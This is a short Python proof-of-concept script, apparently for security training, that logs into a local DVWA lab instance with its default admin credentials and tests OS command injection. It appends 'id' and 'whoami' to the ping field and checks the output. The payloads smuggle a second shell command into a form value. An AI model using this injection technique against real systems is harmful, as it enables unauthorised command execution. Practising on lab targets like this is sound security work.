
import re
import requests
from urllib.parse import urljoin

BASE_URL = "http://127.0.0.1:8080"
SESSION = requests.Session()

# Log in to DVWA
login_url = urljoin(BASE_URL, "/login.php")
response = SESSION.get(login_url, timeout=10)

token = re.search(
    r"name=['\"]user_token['\"] value=['\"]([^'\"]+)['\"]",
    response.text
)

if not token:
    print("Could not find DVWA login token.")
    raise SystemExit(1)

login_response = SESSION.post(login_url, data={
    "username": "admin",
    "password": "password",
    "Login": "Login",
    "user_token": token.group(1)
}, timeout=10)

if "Logout" not in login_response.text:
    print("Authentication failed.")
    raise SystemExit(1)

# Set DVWA security to Low
SESSION.cookies.set("security", "low")

# Test harmless OS command execution
target_url = urljoin(BASE_URL, "/vulnerabilities/exec/")

tests = [
    ("id", "127.0.0.1; id", "uid="),
    ("whoami", "127.0.0.1; whoami", "www-data")
]

print("OS Command Injection PoC")
print("========================")

for name, payload, expected in tests:
    response = SESSION.post(
        target_url,
        data={
            "ip": payload,
            "Submit": "Submit"
        },
        timeout=15
    )

    confirmed = (
        response.status_code == 200
        and expected in response.text
    )

    print(f"\nTest: {name}")
    print(f"HTTP Status: {response.status_code}")
    print(f"Command execution confirmed: {confirmed}")

    if not confirmed:
        print("Test failed. Review the response and DVWA configuration.")
        raise SystemExit(1)

print("\nFinding confirmed: OS command injection.")
print("Execution account: www-data")
